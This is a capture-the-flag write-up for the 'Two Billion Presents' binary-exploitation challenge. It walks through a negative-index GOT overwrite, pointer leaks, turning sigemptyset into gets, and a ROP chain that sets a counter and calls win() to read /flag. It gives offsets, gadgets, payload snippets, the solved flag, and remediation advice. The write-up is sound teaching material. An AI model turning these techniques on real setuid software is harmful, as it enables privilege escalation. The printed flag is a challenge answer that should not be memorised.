---
title: "Advent of Pwn — Day 04: Two Billion Presents"
description: "Santa must deliver two billion presents, but the menu-driven program only increments the counter once per delivery. The hidden win() function reads /flag only when the global counter is exactly 0x77359400 (2…"
published: "2026-12-07"
updated: "2026-12-07"
event: "advent-of-pwn"
category: "Binary Exploitation"
kind: "writeup"
status: "solved"
tags: ["Binary Exploitation", "advent-of-pwn", "Writeup", "rop"]
readingTime: 3
wordCount: 609
featured: false
sourcePath: "~/ctf/advent-of-pwn/day-04-two-billion-presents/WRITEUP.md"
---

# Advent of Pwn — Day 04: Two Billion Presents

## Challenge overview

Santa must deliver two billion presents, but the menu-driven program only increments the counter once per delivery. The hidden `win()` function reads `/flag` only when the global counter is exactly `0x77359400` (2,000,000,000).

The supplied executable is a setuid PIE binary with symbols, NX, partial RELRO, and no stack canary.

## Flag

```text
pwn.college{os_yBertulBsx5YknO3ENrbdTv4.0VOwADOywyNyQzM3EzW}
```

## Relevant program state

| Object | PIE offset | Purpose |
| --- | ---: | --- |
| `load_sleigh` | `0x12c0` | Address printed by the stop planner |
| `main` | `0x1390` | Re-entered for a fresh stack frame |
| `win` | `0x1220` | Reads `/flag` after checking the counter |
| `route` | `0x4080` | Four function pointers invoked by option 6 |
| `delivered` | `0x40b0` | Required to contain `0x77359400` |
| `alarm@GOT` | `0x4030` | Reached as `route[-10]` |
| `sigemptyset@GOT` | `0x4040` | Reached as `route[-8]` |
| `open@GOT` | `0x4058` | Used temporarily as a write target |

`win()` checks the counter before opening, reading, writing, and exiting. The exploit sets it once and then calls `win()` normally.

## 1. Signed out-of-bounds route write

The stop planner reads a signed stop number and rejects only values greater than or equal to four:

```asm
movsxd rcx, DWORD PTR [rsp]
lea    rdx, [rip+route]
mov    QWORD PTR [rdx+rcx*8], rax
```

Negative indices are accepted. Since `route` is at `0x4080`, indices from `-1` through `-16` overwrite lazy-binding GOT entries and other writable data below it.

The planner also prints `load_sleigh`, so subtracting its symbol offset `0x12c0` from the printed pointer gives the PIE base.

## 2. Building a reusable arbitrary string read

Several code-reuse steps turn the planner into a reusable memory-disclosure primitive.

### Nested route dispatcher

Set:

```text
alarm@GOT = main+0x14f9
route[1]  = 0x1016  (add rsp,8 ; ret)
```

`main+0x14f9` invokes the route pointers. The nested calls add stack frames; `route[1]` discards the extra eight bytes and returns to the original menu at `0x1476` with the correct stack pointer.

### Controlled `%s` argument

Set:

```text
route[0] = 0x1308
```

Offset `0x1308` is the tail of `feed_reindeer`:

```asm
lea  rdi, [rip+format]   # "%s munches a carrot.\n"
xor  eax, eax
jmp  printf@plt
```

After each planner operation, glibc leaves `rsi` equal to the parsed Elf address. The nested alarm dispatcher reaches this tail with `rsi` pointing to an attacker-selected address.

`route[-5]` corresponds to `open@GOT`, which is used only as a disposable write target. The exploit first reads the known string at `0x2043` and verifies that it returns `/flag`. It then reads `printf@GOT` at `0x4020`, recovering the resolved libc `printf` pointer.

```python
printf = u64(raw[:8].ljust(8, b"\0"))
libc = printf - libc_database.symbols["printf"]
```

The matching remote libc is saved as `libc.so.6`.

## 3. Restoring required functions

Before the final stage:

```text
route[0]   = load_sleigh
alarm@GOT = ret
open@GOT  = libc open
```

Restoring `open` is essential because `win()` calls it, and the disclosure stage used `open@GOT` as a write target.

## 4. Turning startup `sigemptyset` into `gets`

A fresh `main()` performs:

```asm
lea  rdi, [rsp+0x18]
call sigemptyset@plt
```

Overwrite `sigemptyset@GOT` with libc `gets` and set `route[0] = main`. Option 6 recursively enters `main`, turning that startup call into an unbounded read at `new_rsp+0x18`.

### Important input detail

Send option 6 and the overflow on the same line:

```python
io.sendlineafter(b"> ", b"6" + payload + b"\n")
```

`scanf("%d")` leaves the first non-digit byte for the next read. If the input is `6\n<payload>`, `gets` consumes only the empty line after `6` and returns without writing the payload. With `6<payload>`, `gets` receives the full overflow.

## 5. ROP to set the counter and call `win`

The recursive frame’s saved return address is `0xc0` bytes after the `sigemptyset` destination.

The chain uses two PIE gadgets:

```text
0x1626: pop rdi ; pop rbp ; ret
0x1624: pop rsi ; pop r15 ; pop rbp ; ret
```

It then calls the existing `__isoc99_scanf@PLT` with:

```c
__isoc99_scanf("%lx", &delivered);
```

The input is `0x77359400`. One additional `ret` aligns the stack before entering `win()`.

Final chain:

```text
pop rdi ; pop rbp ; ret
"%lx"
padding
pop rsi ; pop r15 ; pop rbp ; ret
&delivered
padding
padding
__isoc99_scanf@PLT
ret
win
```

After the recursive menu appears, option 5 with stop number 4 takes the invalid-stop epilogue and starts the ROP chain. `win()` then opens, reads, and prints `/flag` with the binary’s root privileges.

## Reproduction

Local validation:

```bash
python3 day-04-two-billion-presents/solve.py LOCAL
```

Output:

```text
pwn.college{LOCAL_ROP_TEST_SUCCESS}
```

Remote exploit:

```bash
python3 day-04-two-billion-presents/solve.py
```

Verified output:

```text
pwn.college{os_yBertulBsx5YknO3ENrbdTv4.0VOwADOywyNyQzM3EzW}
```

## Remediation

- Reject stop indices outside `0..3`, including all negative values.
- Do not expose code pointers in user-facing output.
- Avoid writable indirect calls through user-influenced GOT entries; full RELRO would block these overwrites.
- Treat all route pointers as untrusted and validate them against a fixed allowlist.
- Avoid privileged execution of a menu with arbitrary function-pointer invocation.
